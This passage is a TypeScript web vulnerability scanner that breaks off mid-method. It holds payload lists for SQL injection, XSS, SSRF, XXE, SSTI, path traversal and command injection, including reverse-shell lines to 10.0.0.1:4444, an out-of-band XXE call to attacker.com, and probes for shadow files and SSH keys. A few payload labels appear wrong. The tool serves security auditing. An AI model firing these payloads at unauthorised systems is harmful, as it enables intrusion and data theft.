/**
 * Professional-Grade Web Vulnerability Scanner
 * Comparable to OWASP ZAP / Burp Suite Pro Active Scanner
 * 
 * Features:
 * - SQL Injection (Error, Boolean, Time-based, UNION)
 * - XSS (Reflected, Stored, DOM-based)
 * - SSRF (Internal IPs, Cloud Metadata, Protocol Smuggling)
 * - Path Traversal / LFI
 * - Command Injection
 * - XXE Detection
 * - SSTI Detection
 * - Security Headers Analysis
 * - Information Disclosure
 * - Technology Fingerprinting (Wappalyzer-like)
 */

import { EventEmitter } from 'events';
import * as http from 'http';
import * as https from 'https';
import { URL } from 'url';
import * as dns from 'dns';

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

export interface VulnerabilityFinding {
  id: string;
  type: string;
  severity: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW' | 'INFO';
  confidence: number; // 0.0 - 1.0
  title: string;
  description: string;
  location: {
    url: string;
    method: string;
    parameter?: string;
    header?: string;
  };
  evidence: {
    request: string;
    response: string;
    payload: string;
    extracted?: string;
  };
  remediation: string;
  references: string[];
  cwe?: string;
  cvssScore?: number;
  owaspCategory?: string;
}

export interface CrawledPage {
  url: string;
  statusCode: number;
  contentType: string;
  headers: Record<string, string>;
  forms: FormDefinition[];
  links: string[];
  comments: string[];
  technologies: string[];
  timestamp: Date;
}

export interface FormDefinition {
  action: string;
  method: string;
  inputs: FormInput[];
  enctype?: string;
}

export interface FormInput {
  name: string;
  type: string;
  value?: string;
}

export interface WebScanConfig {
  targetUrl: string;
  maxDepth?: number;
  maxUrls?: number;
  enableSqli?: boolean;
  enableXss?: boolean;
  enableSsrf?: boolean;
  enablePathTraversal?: boolean;
  enableCommandInjection?: boolean;
  enableXxe?: boolean;
  enableSsti?: boolean;
  enableHeaderAnalysis?: boolean;
  enableInfoDisclosure?: boolean;
  rateLimitMs?: number;
  timeout?: number;
  userAgent?: string;
  followRedirects?: boolean;
  cookies?: string;
  headers?: Record<string, string>;
}

export interface ScanProgress {
  phase: string;
  progress: number;
  currentUrl?: string;
  findingsCount: number;
  urlsScanned: number;
  totalUrls: number;
  message: string;
}

export interface WebScanResult {
  targetUrl: string;
  startTime: Date;
  endTime: Date;
  duration: number;
  pagesScanned: number;
  findings: VulnerabilityFinding[];
  crawledPages: CrawledPage[];
  technologies: string[];
  summary: {
    critical: number;
    high: number;
    medium: number;
    low: number;
    info: number;
  };
}

// ============================================================================
// HTTP CLIENT (No external dependencies)
// ============================================================================

interface HttpResponse {
  status: number;
  headers: Record<string, string>;
  body: string;
  url: string;
  responseTime: number;
  redirectedTo?: string;
}

class HttpClient {
  private config: Pick<WebScanConfig, 'timeout' | 'userAgent' | 'followRedirects' | 'cookies' | 'headers'>;

  constructor(config: any = {}) {
    this.config = {
      timeout: config.timeout || 10000,
      userAgent: config.userAgent || 'SecAuditBot/2.0 (+https://example.com/bot)',
      followRedirects: config.followRedirects !== false,
      cookies: config.cookies || '',
      headers: config.headers || {},
    };
  }

  async get(urlStr: string, customHeaders?: Record<string, string>): Promise<HttpResponse> {
    return this.request(urlStr, 'GET', undefined, customHeaders);
  }

  async post(urlStr: string, body: any, customHeaders?: Record<string, string>): Promise<HttpResponse> {
    return this.request(urlStr, 'POST', body, customHeaders);
  }

  private request(urlStr: string, method: string, body?: any, customHeaders?: Record<string, string>): Promise<HttpResponse> {
    return new Promise((resolve, reject) => {
      const startTime = Date.now();
      
      try {
        const parsedUrl = new URL(urlStr);
        const isHttps = parsedUrl.protocol === 'https:';
        
        const options: http.RequestOptions | https.RequestOptions = {
          hostname: parsedUrl.hostname,
          port: parseInt(parsedUrl.port) || (isHttps ? 443 : 80),
          path: parsedUrl.pathname + parsedUrl.search,
          method,
          headers: {
            'User-Agent': this.config.userAgent!,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'identity', // Don't compress for easier analysis
            ...this.config.headers,
            ...customHeaders,
          },
          timeout: this.config.timeout,
        };

        if (this.config.cookies) {
          options.headers!['Cookie'] = this.config.cookies!;
        }

        if (body && method === 'POST') {
          const bodyStr = typeof body === 'string' ? body : JSON.stringify(body);
          options.headers!['Content-Type'] = 'application/x-www-form-urlencoded';
          options.headers!['Content-Length'] = Buffer.byteLength(bodyStr).toString();
        }

        const req = isHttps ? https.request(options, (res) => this.handleResponse(res, resolve, reject, startTime)) : http.request(options, (res) => this.handleResponse(res, resolve, reject, startTime));

        req.on('error', (err) => reject(err));
        req.on('timeout', () => {
          req.destroy();
          reject(new Error(`Request timeout after ${this.config.timeout}ms`));
        });

        if (body && method === 'POST') {
          req.write(typeof body === 'string' ? body : JSON.stringify(body));
        }

        req.end();
      } catch (error) {
        reject(error);
      }
    });
  }

  private handleResponse(res: http.IncomingMessage, resolve: (value: unknown) => void, reject: (reason?: any) => void, startTime: number): void {
    let data = '';
    const headers: Record<string, string> = {};
    
    // Copy headers
    for (const [key, value] of Object.entries(res.headers)) {
      headers[key] = Array.isArray(value) ? value[0] : value;
    }

    res.on('data', (chunk: Buffer) => {
      data += chunk.toString();
      
      // Limit response size to prevent memory issues
      if (data.length > 5 * 1024 * 1024) {
        res.destroy();
      }
    });

    res.on('end', () => {
      resolve({
        status: res.statusCode || 0,
        headers,
        body: data.substring(0, 500000), // Limit stored response
        url: res.url || '',
        responseTime: Date.now() - startTime,
        redirectedTo: headers['location'],
      });
    });

    res.on('error', (err) => reject(err));
  }
}

// ============================================================================
// PAYLOAD DATABASES
// ============================================================================

const SQL_INJECTION_PAYLOADS = [
  // Error-based payloads
  { payload: "'", name: "Single Quote", databases: ['all'], type: 'error' },
  { payload: '"', name: "Double Quote", databases: ['all'], type: 'error' },
  { payload: "' OR 1=1--", name: "OR True Classic", databases: ['all'], type: 'error' },
  { payload: "' OR '1'='1", name: "OR True String", databases: ['all'], type: 'error' },
  { payload: "') OR ('1'='1", name: "Parenthesis Bypass", databases: ['all'], type: 'error' },
  { payload: "1; DROP TABLE users--", name: "Stacked Query", databases: ['mysql', 'sqlite'], type: 'error' },
  
  // MySQL specific
  { payload: "' UNION SELECT NULL--", name: "MySQL UNION", databases: ['mysql'], type: 'union' },
  { payload: "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--", name: "MySQL ExtractValue", databases: ['mysql'], type: 'error' },
  { payload: "' AND UPDATEXML(1,CONCAT(0x7e,VERSION()),1)--", name: "MySQL UpdateXML", databases: ['mysql'], type: 'error' },
  { payload: "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", name: "MySQL Time-Based", databases: ['mysql'], type: 'time' },
  { payload: "' AND BENCHMARK(5000000,SHA1('test'))--", name: "MySQL Benchmark", databases: ['mysql'], type: 'time' },
  { payload: "' GROUP BY CONCAT_WS(0x3a,VERSION(),DATABASE(),USER())--", name: "MySQL Group By", databases: ['mysql'], type: 'error' },
  
  // PostgreSQL specific
  { payload: "'::int=", name: "PostgreSQL Cast", databases: ['postgresql'], type: 'error' },
  { payload: "'; SELECT pg_sleep(5)--", name: "PostgreSQL Sleep", databases: ['postgresql'], type: 'time' },
  { payload: "' AND 1=CAST(CHAR(65) AS INT)--", name: "PostgreSQL Cast Error", databases: ['postgresql'], type: 'error' },
  { payload: "' UNION SELECT version(),current_database(),NULL--", name: "PostgreSQL UNION", databases: ['postgresql'], type: 'union' },
  { payload: "'; COPY pg_read_file('/etc/passwd') TO stdout--", name: "PostgreSQL File Read", databases: ['postgresql'], type: 'error' },
  
  // MSSQL specific
  { payload: "' AND 1=CONVERT(INT,(SELECT @@version))--", name: "MSSQL Convert", databases: ['mssql'], type: 'error' },
  { payload: "'; WAITFOR DELAY '0:0:5'--", name: "MSSQL Waitfor", databases: ['mssql'], type: 'time' },
  { payload: "' UNION SELECT NULL,NULL,NULL--", name: "MSSQL UNION", databases: ['mssql'], type: 'union' },
  { payload: "'; EXEC xp_cmdshell('echo test')--", name: "MSSQL xp_cmdshell", databases: ['mssql'], type: 'error' },
  
  // Oracle specific
  { payload: "'||UTL_INADDR.GET_HOST_NAME((SELECT VERSION FROM V$INSTANCE))||'", name: "Oracle UTL_INADDR", databases: ['oracle'], type: 'error' },
  { payload: "'||(SELECT COUNT(*) FROM ALL_TABLES)||'", name: "Oracle Count", databases: ['oracle'], type: 'error' },
  { payload: "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('A',5)--", name: "Oracle Pipe", databases: ['oracle'], type: 'time' },
  
  // SQLite specific
  { payload: "' UNION SELECT sqlite_version(),NULL--", name: "SQLite Version", databases: ['sqlite'], type: 'union' },
  { payload: "' AND 1=load_extension('libtest')--", name: "SQLite Extension", databases: ['sqlite'], type: 'error' },
  
  // NoSQL MongoDB
  { payload: '{"$ne": ""}', name: "MongoDB Not Equal", databases: ['mongodb'], type: 'nosql' },
  { payload: '{"$gt": ""}', name: "MongoDB Greater Than", databases: ['mongodb'], type: 'nosql' },
  { payload: '{"$where": "true"}', name: "MongoDB Where", databases: ['mongodb'], type: 'nosql' },
];

const XSS_PAYLOADS = [
  // Basic reflected XSS
  { payload: '<script>alert(1)</script>', name: "Script Tag", context: 'html' },
  { payload: '<img src=x onerror=alert(1)>', name: "Img Onerror", context: 'html' },
  { payload: '<svg onload=alert(1)>', name: "SVG Onload", context: 'html' },
  { payload: '<body onload=alert(1)>', name: "Body Onload", context: 'html' },
  { payload: '<iframe src="javascript:alert(1)">', name: "Iframe JS", context: 'html' },
  { payload: '<input onfocus=alert(1) autofocus>', name: "Input Onfocus", context: 'html' },
  { payload: '<marquee onstart=alert(1)>', name: "Marquee Onstart", context: 'html' },
  { payload: '<details open ontoggle=alert(1)>', name: "Details Ontoggle", context: 'html' },
  { payload: '<video><source onerror=alert(1)>', name: "Video Source Error", context: 'html' },
  { payload: '<audio src=x onerror=alert(1)>', name: "Audio Src Error", context: 'html' },
  
  // Attribute-based XSS
  { payload: '" onmouseover="alert(1)', name: "Onmouseover", context: 'attribute' },
  { payload: "' onfocus='alert(1)' autofocus='", name: "Onfocus Input", context: 'attribute' },
  { payload: '" onclick="alert(1)', name: "Onclick", context: 'attribute' },
  { payload: '" x="\'" y="\'" onmouseout="alert(1)"', name: "Event Breakout", context: 'attribute' },
  
  // JavaScript URI
  { payload: 'javascript:alert(1)', name: "JavaScript URI", context: 'href' },
  { payload: 'data:text/html,<script>alert(1)</script>', name: "Data URI", context: 'href' },
  
  // Encoding bypasses
  { payload: '<script>&#97;lert(1)</script>', name: "HTML Entity Encode", context: 'html' },
  { payload: '<img src=x onerror=&#97;lert(1)>', name: "Entity Img", context: 'html' },
  { payload: '<ScrIpT>alert(1)</sCrIpT>', name: "Mixed Case", context: 'html' },
  { payload: '<script/src=data:,alert(1)//', name: "Script Src Data", context: 'html' },
  { payload: '<svg/onload=alert(1)>', name: "SVG No Space", context: 'html' },
  { payload: '{{constructor.constructor("return this")()}}', name: "Angular Template Injection", context: 'template' },
  { payload: '${7*7}', name: "Expression Language Test", context: 'template' },
  { payload: '#{7*7}', name: "Ruby ERB Test", context: 'template' },
];

const SSRF_PAYLOADS = [
  // Internal IP addresses
  { payload: 'http://127.0.0.1', name: "Localhost IPv4", internal: true },
  { payload: 'http://127.0.0.1:22', name: "Localhost SSH", internal: true },
  { payload: 'http://127.0.0.1:80', name: "Localhost HTTP", internal: true },
  { payload: 'http://127.0.0.1:3306', name: "Localhost MySQL", internal: true },
  { payload: 'http://localhost', name: "Localhost Hostname", internal: true },
  { payload: 'http://0.0.0.0', name: "Zero Address", internal: true },
  { payload: 'http://[::1]', name: "Localhost IPv6", internal: true },
  
  // Private networks
  { payload: 'http://10.0.0.1', name: "RFC1918 Class A", internal: true },
  { payload: 'http://172.16.0.1', name: "RFC1918 Class B", internal: true },
  { payload: 'http://192.168.1.1', name: "RFC1918 Class C", internal: true },
  { payload: 'http://169.254.169.254', name: "AWS Metadata", cloud: true },
  { payload: 'http://metadata.google.internal', name: "GCP Metadata", cloud: true },
  { payload: 'http://169.254.169.254/latest/meta-data/', name: "AWS Meta Path", cloud: true },
  { payload: 'http://100.100.100.200/latest/meta-data/', name: "GCP Meta Path", cloud: true },
  
  // Protocol smuggling
  { payload: 'file:///etc/passwd', name: "File Protocol", protocol: true },
  { payload: 'dict://127.0.0.1:6379/INFO', name: "Redis Dict", protocol: true },
  { payload: 'gopher://127.0.0.1:25/SMTP', name: "SMTP Gopher", protocol: true },
  { payload: 'netdoc://127.0.0.1:80/', name: "NetDoc Protocol", protocol: true },
  
  // DNS rebinding indicators
  { payload: 'http://evil.com', name: "External Domain", external: true },
  { payload: 'http://attacker.com', name: "Attacker Domain", external: true },
];

const PATH_TRAVERSAL_PAYLOADS = [
  // Basic traversal
  { payload: '../../../etc/passwd', name: "Basic Unix Path" },
  { payload: '..\\..\\..\\windows\\system32\\config\\sam', name: "Basic Windows Path" },
  { payload: '....//....//....//etc/passwd', name: "Double Slash Bypass" },
  { payload: '%2e%2e%2f%2e%2e%2fetc%2fpasswd', name: "URL Encoded" },
  { payload: '%252e%252e%252fetc%252fpasswd', name: "Double URL Encoded" },
  { payload: '..%c0%af..%c0%af..%c0%afetc/passwd', name: "UTF-8 Overlong" },
  { payload: '..%ef%bc%8f..%ef%bc%8fetc/passwd', name: "Unicode Fullwidth" },
  { payload: '....\/....\/....\/etc/passwd', name: "Backslash Bypass" },
  { payload: '/././././etc/passwd', name: "Dot Slash" },
  { payload: '//....//....//etc/passwd', name: "Absolute Bypass" },
  { payload: '/etc/shadow%00', name: "Null Byte" },
  { payload: '..../..../..//etc/passwd', name: "Trailing Slash" },
  
  // PHP wrappers
  { payload: 'php://filter/read=convert.base64-encode/etc/passwd', name: "PHP Filter Base64" },
  { payload: 'php://filter/convert.iconv.UTF-8.UTF-7/resource=/etc/passwd', name: "PHP Iconv" },
  { payload: 'data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==', name: "PHP Data Wrapper" },
  { payload: 'expect://id', name: "PHP Expect" },
  { payload: 'phar://test.phar/test.txt', name: "PHP Phar" },
  { payload: 'zip:///var/www/html/upload.zip%23shell.php', name: "PHP Zip" },
  
  // Windows specific
  { payload: '..\\..\\..\\windows\\win.ini', name: "Windows win.ini" },
  { payload: '..\\..\\..\\boot.ini', name: "Windows boot.ini" },
  { payload: '....//....//windows/system32/drivers/etc/hosts', name: "Windows hosts" },
];

const COMMAND_INJECTION_PAYLOADS = [
  // Basic command separators
  { payload: '; cat /etc/passwd', name: "Semicolon", os: 'unix' },
  { payload: '| cat /etc/passwd', name: "Pipe", os: 'unix' },
  { payload: '$(cat /etc/passwd)', name: "Substitution", os: 'unix' },
  { payload: '`cat /etc/passwd`', name: "Backtick", os: 'unix' },
  { payload: '&& cat /etc/passwd', name: "AND Command", os: 'unix' },
  { payload: '|| cat /etc/passwd', name: "OR Command", os: 'unix' },
  { payload: '\ncat /etc/passwd\n', name: "Newline", os: 'unix' },
  { payload: '%0acat /etc/passwd', name: "Newline Encoded", os: 'unix' },
  
  // Windows specific
  { payload: '& whoami', name: "Ampersand Windows", os: 'windows' },
  { payload: '| whoami', name: "Pipe Windows", os: 'windows' },
  { payload: '& dir C:\\', name: "Dir Windows", os: 'windows' },
  { payload: '%26whoami', name: "Encoded Ampersand", os: 'windows' },
  
  // Blind injection (time-based)
  { payload: '; sleep 5', name: "Sleep Unix", os: 'unix', blind: true },
  { payload: '| ping -c 10 127.0.0.1', name: "Ping Unix", os: 'unix', blind: true },
  { payload: '& timeout /t 5 > nul', name: "Timeout Windows", os: 'windows', blind: true },
  { payload: '&& ping -n 11 127.0.0.1', name: "Ping Windows", os: 'windows', blind: true },
  
  // Reverse shell patterns (detection only)
  { payload: '; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', name: "Bash Reverse Shell", os: 'unix', dangerous: true },
  { payload: '| nc -e /bin/sh 10.0.0.1 4444', name: "Netcat Reverse Shell", os: 'unix', dangerous: true },
];

const XXE_PAYLOADS = [
  { payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', name: "Basic XXE File Read" },
  { payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><root>&xxe;</root>', name: "XXE Shadow File" },
  { payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///dev/random">]><root>&xxe;</root>', name: "XXE DoS Random" },
  { payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com">% xxe;]><root></root>', name: "OOB XXE Parameter" },
  { payload: '<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ENTITY a SYSTEM "file:///etc/passwd">]><root>&a;</root>', name: "XXE ISO Encoding" },
  { payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe PUBLIC "foo" "file:///etc/passwd">]><root>&xxe;</root>', name: "XXE Public DTD" },
];

const SSTI_PAYLOADS = [
  // Jinja2
  { payload: '{{7*7}}', engine: 'jinja2', expected: '49' },
  { payload: '{{config}}', engine: 'jinja2', expected: 'config' },
  { payload: "{{''.__class__.__mro__}}", engine: 'jinja2', expected: 'class' },
  { payload: '{% for x in ().__class__.__base__.__subclasses__() %}{{x}}{% endfor %}', engine: 'jinja2', expected: 'subclasses' },
  
  // Twig
  { payload: '{{_self.env.registerFilter("id")}}', engine: 'twig', expected: 'filter' },
  { payload: '{{["id"]|map("id")|join(",")}}', engine: 'twig', expected: 'join' },
  
  // Freemarker
  { payload: '${"freemarker templates"}', engine: 'freemarker', expected: 'freemarker' },
  { payload: '${7*7}', engine: 'freemarker', expected: '49' },
  
  // Velocity
  { payload: '#set($x=7*7)${x}', engine: 'velocity', expected: '49' },
  { payload: '${7*7}', engine: 'velocity', expected: '49' },
  
  // Smarty
  { payload: '{$smarty.version}', engine: 'smarty', expected: 'version' },
  { payload: '{php}echo `id`;{/php}', engine: 'smarty', expected: 'uid=' },
  
  // Mako / Python
  { payload: '${7*7}', engine: 'mako', expected: '49' },
  { payload: '<%= 7*7 %>', engine: 'erb', expected: '49' },
  
  // Generic detection
  { payload: '${{7*7}}', engine: 'generic', expected: '49' },
  { payload: '#{7*7}', engine: 'generic', expected: '49' },
];

// Security Headers Configuration
const SECURITY_HEADERS = [
  { header: 'Strict-Transport-Security', shortName: 'HSTS', severity: 'HIGH', description: 'HTTP Strict Transport Security enforces secure connections' },
  { header: 'Content-Security-Policy', shortName: 'CSP', severity: 'HIGH', description: 'Content Security Policy helps prevent XSS attacks' },
  { header: 'X-Frame-Options', shortName: 'XFO', severity: 'MEDIUM', description: 'Protects against clickjacking attacks' },
  { header: 'X-Content-Type-Options', shortName: 'XCTO', severity: 'LOW', description: 'Prevents MIME sniffing' },
  { header: 'X-XSS-Protection', shortName: 'XXSSP', severity: 'LOW', description: 'Built-in XSS filter (deprecated but still useful)' },
  { header: 'Referrer-Policy', shortName: 'RP', severity: 'LOW', description: 'Controls referrer information in links' },
  { header: 'Permissions-Policy', shortName: 'PP', severity: 'MEDIUM', description: 'Controls browser features access' },
  { header: 'Cross-Origin-Opener-Policy', shortName: 'COOP', severity: 'LOW', description: 'Isolate browsing contexts' },
  { header: 'Cross-Origin-Embedder-Policy', shortName: 'COEP', severity: 'LOW', description: 'Control resource embedding' },
  { header: 'Cross-Origin-Resource-Policy', shortName: 'CORP', severity: 'LOW', description: 'Control cross-origin resource sharing' },
  { header: 'Cache-Control', shortName: 'CC', severity: 'INFO', description: 'Caching directives' },
  { header: 'Pragma', shortName: 'PRAGMA', severity: 'INFO', description: 'HTTP/1.0 caching directive' },
];

// Information disclosure paths
const DISCLOSURE_PATHS = [
  { path: '/.git/config', name: 'Git Config', severity: 'HIGH' },
  { path: '/.git/HEAD', name: 'Git HEAD', severity: 'HIGH' },
  { path: '/.svn/entries', name: 'SVN Entries', severity: 'HIGH' },
  { path: '/.env', name: 'Env File', severity: 'CRITICAL' },
  { path: '/.env.backup', name: 'Env Backup', severity: 'CRITICAL' },
  { path: '/.htaccess', name: 'HTAccess', severity: 'MEDIUM' },
  { path: '/.htpasswd', name: 'HTPasswd', severity: 'CRITICAL' },
  { path: '/web.config', name: 'Web Config', severity: 'HIGH' },
  { path: '/robots.txt', name: 'Robots Txt', severity: 'LOW' },
  { path: '/sitemap.xml', name: 'Sitemap XML', severity: 'INFO' },
  { path: '/security.txt', name: 'Security Txt', severity: 'INFO' },
  { path: '/.well-known/security.txt', name: 'Well-Known Security', severity: 'INFO' },
  { path: '/wp-config.php', name: 'WordPress Config', severity: 'CRITICAL' },
  { path: '/wp-login.php', name: 'WordPress Login', severity: 'INFO' },
  { path: '/admin/', name: 'Admin Directory', severity: 'INFO' },
  { path: '/administrator/', name: 'Joomla Admin', severity: 'INFO' },
  { path: '/phpmyadmin/', name: 'PhpMyAdmin', severity: 'HIGH' },
  { path: '/mysql/', name: 'MySQL Admin', severity: 'HIGH' },
  { path: '/console/', name: 'Console', severity: 'HIGH' },
  { path: '/actuator', name: 'Spring Actuator', severity: 'HIGH' },
  { path: '/actuator/env', name: 'Spring Env', severity: 'CRITICAL' },
  { path: '/api/swagger-ui.html', name: 'Swagger UI', severity: 'INFO' },
  { path: '/api/docs', name: 'API Docs', severity: 'INFO' },
  { path: '/server-status', name: 'Apache Status', severity: 'HIGH' },
  { path: '/server-info', name: 'Apache Info', severity: 'HIGH' },
  { path: '/.DS_Store', name: 'DS Store', severity: 'LOW' },
  { path: '/backup.sql', name: 'SQL Backup', severity: 'CRITICAL' },
  { path: '/database.sql', name: 'Database Dump', severity: 'CRITICAL' },
  { path: '/db.sql', name: 'DB Dump', severity: 'CRITICAL' },
  { path: '/dump.sql', name: 'SQL Dump', severity: 'CRITICAL' },
  { path: '/debug/', name: 'Debug Dir', severity: 'MEDIUM' },
  { path: '/test/', name: 'Test Dir', severity: 'LOW' },
  { path: '/tmp/', name: 'Tmp Dir', severity: 'LOW' },
  { path: '/temp/', name: 'Temp Dir', severity: 'LOW' },
  { path: '/logs/', name: 'Logs Dir', severity: 'MEDIUM' },
  { path: '/log/', name: 'Log Dir', severity: 'MEDIUM' },
  { path: '/.bash_history', name: 'Bash History', severity: 'CRITICAL' },
  { path: '/.ssh/id_rsa', name: 'SSH Private Key', severity: 'CRITICAL' },
  { path: '/package.json', name: 'Package Json', severity: 'LOW' },
  { path: '/composer.json', name: 'Composer Json', severity: 'LOW' },
  { path: '/Gemfile', name: 'Gemfile', severity: 'LOW' },
  { path: '/pom.xml', name: 'Maven POM', severity: 'LOW' },
  { path: '/WEB-INF/web.xml', name: 'Web XML', severity: 'HIGH' },
];

// Technology fingerprints
const TECHNOLOGY_FINGERPRINTS = [
  // CMS
  { pattern: /wp-content|wordpress|wp-includes/i, name: 'WordPress', category: 'CMS' },
  { pattern: /Drupal/i, name: 'Drupal', category: 'CMS' },
  { pattern: /Joomla/i, name: 'Joomla', category: 'CMS' },
  { pattern: /Magento/i, name: 'Magento', category: 'E-commerce' },
  { pattern: /Shopify/i, name: 'Shopify', category: 'E-commerce' },
  { pattern: /woocommerce/i, name: 'WooCommerce', category: 'E-commerce' },
  { pattern: /prestashop/i, name: 'PrestaShop', category: 'E-commerce' },
  
  // Frameworks
  { pattern: /react/i, name: 'React', category: 'Framework' },
  { pattern: /angular/i, name: 'Angular', category: 'Framework' },
  { pattern: /vue\.js/i, name: 'Vue.js', category: 'Framework' },
  { pattern: /jquery/i, name: 'jQuery', category: 'Library' },
  { pattern: /next\.js/i, name: 'Next.js', category: 'Framework' },
  { pattern: /nuxt\.js/i, name: 'Nuxt.js', category: 'Framework' },
  { pattern: /express/i, name: 'Express.js', category: 'Framework' },
  { pattern: /django/i, name: 'Django', category: 'Framework' },
  { pattern: /flask/i, name: 'Flask', category: 'Framework' },
  { pattern: /rails/i, name: 'Ruby on Rails', category: 'Framework' },
  { pattern: /laravel/i, name: 'Laravel', category: 'Framework' },
  { pattern: /spring/i, name: 'Spring', category: 'Framework' },
  { pattern: /asp\.net/i, name: 'ASP.NET', category: 'Framework' },
  { pattern: /php/i, name: 'PHP', category: 'Language' },
  
  // Servers
  { pattern: /nginx/i, name: 'Nginx', category: 'Server' },
  { pattern: /apache/i, name: 'Apache', category: 'Server' },
  { pattern: /iis/i, name: 'IIS', category: 'Server' },
  { pattern: /cloudflare/i, name: 'Cloudflare', category: 'CDN' },
  { pattern: /aws/i, name: 'AWS', category: 'Cloud' },
  { pattern: /google/i, name: 'Google Cloud', category: 'Cloud' },
  { pattern: /azure/i, name: 'Azure', category: 'Cloud' },
  
  // Libraries
  { pattern: /bootstrap/i, name: 'Bootstrap', category: 'UI Library' },
  { pattern: /tailwindcss/i, name: 'Tailwind CSS', category: 'CSS Framework' },
  { pattern: /font-awesome/i, name: 'Font Awesome', category: 'Icon Library' },
  { pattern: /jquery.*ui/i, name: 'jQuery UI', category: 'UI Library' },
  { pattern: /chart\.js/i, name: 'Chart.js', category: 'Chart Library' },
  { pattern: /d3/i, name: 'D3.js', category: 'Visualization' },
  { pattern: /bootstrap-icons/i, name: 'Bootstrap Icons', category: 'Icon Library' },
];

// ============================================================================
// PROFESSIONAL WEB SCANNER CLASS
// ============================================================================

export class ProfessionalWebScanner extends EventEmitter {
  private config: Required<WebScanConfig>;
  private client: HttpClient;
  private cancelled = false;
  private findings: VulnerabilityFinding[] = [];
  private crawledPages: CrawledPage[] = [];
  private discoveredTechnologies: Set<string> = new Set();

  constructor(config: WebScanConfig) {
    super();

    this.config = {
      targetUrl: config.targetUrl,
      maxDepth: config.maxDepth ?? 3,
      maxUrls: config.maxUrls ?? 50,
      enableSqli: config.enableSqli ?? true,
      enableXss: config.enableXss ?? true,
      enableSsrf: config.enableSsrf ?? true,
      enablePathTraversal: config.enablePathTraversal ?? true,
      enableCommandInjection: config.enableCommandInjection ?? true,
      enableXxe: config.enableXxe ?? true,
      enableSsti: config.enableSsti ?? true,
      enableHeaderAnalysis: config.enableHeaderAnalysis ?? true,
      enableInfoDisclosure: config.enableInfoDisclosure ?? true,
      rateLimitMs: config.rateLimitMs ?? 100,
      timeout: config.timeout ?? 10000,
      userAgent: config.userAgent ?? 'SecAuditBot/2.0',
      followRedirects: config.followRedirects ?? false,
      cookies: config.cookies ?? '',
      headers: config.headers ?? {},
    };

    this.client = new HttpClient(this.config);
  }

  /**
   * Execute full web security scan
   */
  async scan(): Promise<VulnerabilityFinding[]> {
    const startTime = new Date();
    this.findings = [];
    this.crawledPages = [];
    this.discoveredTechnologies.clear();
    this.cancelled = false;

    try {
      this.emit('progress', this.createProgress('Initializing', 0, 'Starting scan...'));

      // Phase 1: Initial Request & Header Analysis
      this.emit('progress', this.createProgress('Initial Analysis', 5, 'Fetching target...'));
      const initialResponse = await this.client.get(this.config.targetUrl);
      const crawledPage = this.parsePage(initialResponse, this.config.targetUrl);
      this.crawledPages.push(crawledPage);

      // Phase 2: Technology Fingerprinting
      this.emit('progress', this.createProgress('Fingerprinting', 15, 'Detecting technologies...'));
      await this.detectTechnologies(initialResponse, crawledPage);

      // Phase 3: Security Headers Analysis
      if (this.config.enableHeaderAnalysis) {
        this.emit('progress', this.createProgress('Header Analysis', 20, 'Analyzing security headers...'));
        await this.analyzeSecurityHeaders(initialResponse);
      }

      // Phase 4: Information Disclosure Check
      if (this.config.enableInfoDisclosure) {
        this.emit('progress', this.createProgress('Information Disclosure', 30, 'Checking for sensitive files...'));
        await this.checkInformationDisclosure();
      }

      // Phase 5: Crawl & Scan Forms
      this.emit('progress', this.createProgress('Vulnerability Scanning', 40, 'Scanning forms and parameters...'));
      
      if (crawledPage.forms.length > 0) {
        for (let i = 0; i < crawledPage.forms.length; i++) {
          if (this.cancelled) break;
          
          const form = crawledPage.forms[i];
          const formUrl = new URL(form.action || this.config.targetUrl, this.config.targetUrl).href;
          
          this.emit('progress', this.createProgress(
            'Vulnerability Scanning',
            40 + ((i / crawledPage.forms.length) * 40),
            `Scanning form ${i + 1}/${crawledPage.forms.length}`
          ));

          // Test each input field
          for (const input of form.inputs) {
            if (this.cancelled) break;
            
            if (this.config.enableSqli) {
              await this.testSqlInjection(formUrl, form.method, input.name);
            }
            if (this.config.enableXss) {
              await this.testXss(formUrl, form.method, input.name);
            }
            if (this.config.enablePathTraversal) {
              await this.testPathTraversal(formUrl, form.method, input.name);
            }
            if (this.config.enableCommandInjection) {
              await this.testCommandInjection(formUrl, form.method, input.name);
            }
            if (this.config.enableSsti) {
              await this.testSsti(formUrl, form.method, input.name);
            }
            
            // Rate limiting
            if (this.config.rateLimitMs > 0) {
              await this.sleep(this.config.rateLimitMs);
            }
          }
        }
      }

      // Phase 6: URL Parameter Scanning
      const urlParams = this.extractUrlParams(this.config.targetUrl);
      if (urlParams.length > 0) {
        for (const param of urlParams) {
          if (this.cancelled) break;
          
          if (this.config.enableSqli) {
            await this.testSqlInjection(this.config.targetUrl, 'GET', param);
          }
          if (this.config.enableXss) {
            await this.testXss(this.config.targetUrl, 'GET', param);
          }
          if (this.config.enableSsrf) {
            await this.testSsrf(this.config.targetUrl, 'GET', param);
          }
        }
      }

      // Phase 7: Generate Summary
      this.emit('progress', this.createProgress('Complete', 100, 'Scan complete!'));

      const endTime = new Date();
      this.emit('complete', {
        targetUrl: this.config.targetUrl,
        startTime,
        endTime,
        duration: endTime.getTime() - startTime.getTime(),
        pagesScanned: this.crawledPages.length,
        findings: this.findings,
        technologies: [...this.discoveredTechnologies],
        summary: this.generateSummary(),
      });

      return this.findings;

    } catch (error: any) {
      this.emit('error', { error: error.message, stack: error.stack });
      throw error;
    }
  }

  /**
   * Crawl website and discover pages
   */
  async crawl(): Promise<CrawledPage[]> {
    const visited = new Set<string>();
